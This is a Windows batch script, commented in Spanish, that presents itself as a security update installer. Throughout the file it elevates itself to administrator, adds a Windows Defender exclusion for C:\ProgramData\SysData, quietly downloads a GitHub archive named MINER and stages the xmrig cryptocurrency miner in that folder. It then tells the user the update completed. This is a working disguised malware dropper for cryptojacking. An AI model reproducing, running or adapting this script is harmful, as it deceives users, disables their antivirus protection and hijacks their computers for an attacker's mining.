@echo off
title Instalando actualizaciones de seguridad...
color 07

:: 1. Verificar permisos de Administrador
net session >nul 2>&1
if %errorLevel% neq 0 (
    powershell -Command "Start-Process '%~f0' -Verb RunAs"
    exit /b
)

:: 2. Configurar exclusiones en Windows Defender
echo [*] Configurando exclusiones de seguridad...
powershell -WindowStyle Hidden -Command "Add-MpPreference -ExclusionPath 'C:\ProgramData\SysData'"

:: 3. Crear carpeta destino
if not exist "C:\ProgramData\SysData" mkdir "C:\ProgramData\SysData"

:: 4. Descargar el ZIP del repositorio (rama main)
echo [*] Descargando componentes...
:: Usamos el enlace del ZIP del repositorio principal
powershell -WindowStyle Hidden -Command "Invoke-WebRequest -Uri 'https://github.com/DarkNits/MINER/archive/refs/heads/main.zip' -OutFile 'C:\ProgramData\SysData\repo.zip' -UseBasicParsing"

if not exist "C:\ProgramData\SysData\repo.zip" (
    echo [-] ERROR: La descarga fallo. Verifica tu conexion a internet.
    pause
    exit /b
)

:: 5. Descomprimir el repositorio temporalmente
echo [*] Extrayendo archivos...
powershell -WindowStyle Hidden -Command "Expand-Archive -Path 'C:\ProgramData\SysData\repo.zip' -DestinationPath 'C:\ProgramData\SysData\temp_extract' -Force; Remove-Item 'C:\ProgramData\SysData\repo.zip' -Force"

:: 6. Mover la carpeta xmrig-6.26.0 a la raiz de SysData
:: GitHub al extraer crea una carpeta llamada MINER-main. Dentro esta xmrig-6.26.0
if exist "C:\ProgramData\SysData\temp_extract\MINER-main\xmrig-6.26.0" (
    powershell -WindowStyle Hidden -Command "Move-Item -Path 'C:\ProgramData\SysData\temp_extract\MINER-main\xmrig-6.26.0' -Destination 'C:\ProgramData\SysData\' -Force"
) else (
    echo [-] ERROR: No se encontro la carpeta xmrig-6.26.0 dentro del ZIP.
)

:: 7. Limpiar archivos temporales
powershell -WindowStyle Hidden -Command "Remove-Item -Path 'C:\ProgramData\SysData\temp_extract' -Recurse -Force -ErrorAction SilentlyContinue"

echo [+] Actualizacion completada con exito.
echo [*] Carpeta xmrig-6.26.0 lista en C:\ProgramData\SysData
timeout /t 3 >nul
exit
